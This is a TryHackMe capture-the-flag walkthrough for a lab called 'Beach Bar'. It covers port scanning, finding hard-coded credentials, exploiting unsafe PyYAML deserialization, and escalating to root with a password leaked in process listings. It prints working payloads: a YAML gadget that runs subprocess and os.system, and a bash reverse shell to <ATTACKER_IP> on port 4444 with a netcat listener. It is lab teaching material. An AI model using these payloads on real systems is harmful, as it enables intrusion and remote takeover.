<h1 align="center"><font color="#ff69b4">Beach Bar</font></h1>

<p align="center"><font color="#ff69b4"><strong>TryHackMe Walkthrough</strong></font></p>

> **At the Beach Bar, even shell access is complimentary.**
>
> The jukebox takes requests. Any kind.

## Overview

This challenge begins with a web application running on a Linux target. The route to root access involves:

1. Enumerating open ports
2. Finding a hidden directory and web credentials
3. Exploiting unsafe YAML deserialization
4. Establishing a reverse shell
5. Escalating privileges

<img src="./assets5/image1.png" style="width:5.44868in;height:4.44854in" />

<img src="./assets5/image2.png" style="width:5.50077in;height:1.73983in" />

## 1. Port and Service Enumeration

I started by scanning the target with Nmap:

```bash
nmap -sCV <TARGET_IP>
```

<img src="./assets5/image3.png" style="width:5.184in;height:3.20367in" />

**Open ports:**

| Port | Service | Details |
|---:|---|---|
| 22 | SSH | OpenSSH |
| 80 | HTTP | Gunicorn |

## 2. Web Directory Enumeration

There are no unusual ports, so the next step was to examine the web application and search for hidden directories.

Several directories appeared, including one that was publicly accessible and others protected by a login page.

<img src="./assets5/image4.png" style="width:5.02873in;height:2.95394in" />

Opening the application redirected to the login page.

## 3. Finding the Login Credentials

I checked the source code for hard-coded credentials. The developers had left a username and password in the page.

<img src="./assets5/image5.png" style="width:6.26806in;height:3.74444in" />

I found the credentials left in the source:

<img src="./assets5/image6.png" style="width:6.26806in;height:2.22292in" />

> **Security issue:** Credentials should never be hard-coded. Short credentials that are identical for the username and password are especially easy to guess or brute-force.

## 4. Exploring the Application

After logging in, the application provided these options:

| Option | Purpose |
|---|---|
| Floor | Main page |
| Import | Upload a song list |
| Export | Download a YAML playlist |

<img src="./assets5/image7.png" style="width:6.26806in;height:0.56458in" />

The import feature accepted a playlist without validating who could upload it or what the file contained.

<img src="./assets5/image8.png" style="width:6.26806in;height:5.65347in" />

## 5. YAML Deserialization and Initial RCE

Because the application used YAML, I investigated PyYAML deserialization behavior and tested the following gadget:

```yaml
!!python/object/apply:subprocess.check_output
```

This tag can achieve remote code execution when an unsafe YAML loader processes untrusted input.

I used it to collect basic system information, and the payload executed successfully.

<img src="./assets5/image9.png" style="width:6.26806in;height:5.83542in" />

### Vulnerabilities Identified

- The YAML input was not type-validated.
- The file format was not validated.
- The uploaded content was not validated.
- The application did not require sufficient authorization checks.

### Reverse Shell

I prepared a reverse shell payload:

```yaml
!!python/object/apply:os.system
["bash -c 'bash -i >& /dev/tcp/<ATTACKER_IP>/4444 0>&1'"]
```

I started a listener on my attacker machine:

```bash
nc -lvnp 4444
```

The payload opened a shell on the target:

<img src="./assets5/image10.png" style="width:6.26806in;height:3.98055in" />

## 6. User Flag

After exploring the system, I located the user flag.

<img src="./assets5/image11.png" style="width:6.26806in;height:1.76944in" />

## 7. Stabilizing the Shell

To get a more stable shell, I spawned a pseudo-terminal:

```bash
python3 -c 'import pty;pty.spawn("/bin/bash")'
```

<img src="./assets5/image12.png" style="width:6.26806in;height:0.70556in" />

I moved the shell to the background with `Ctrl+Z`, then ran:

```bash
stty raw -echo
fg
```

<img src="./assets5/image13.png" style="width:6.26806in;height:1.79375in" />

## 8. Privilege Escalation

With a stable shell, I searched the running processes for references to the jukebox. This led to an exposed password:

```text
Password: SunsetSpritz2024!
```

<img src="./assets5/image14.png" style="width:6.26806in;height:0.64375in" />

I used the password to switch to the root account:

```bash
su root
```

<img src="./assets5/image15.png" style="width:5.26115in;height:1.14599in" />

## 9. Root Flag

The root flag was located after the privilege escalation succeeded.

<img src="./assets5/image16.png" style="width:6.21962in;height:0.69801in" />

<hr>

<p align="center"><font color="#ff69b4"><strong>Beach Bar complete</strong></font></p>
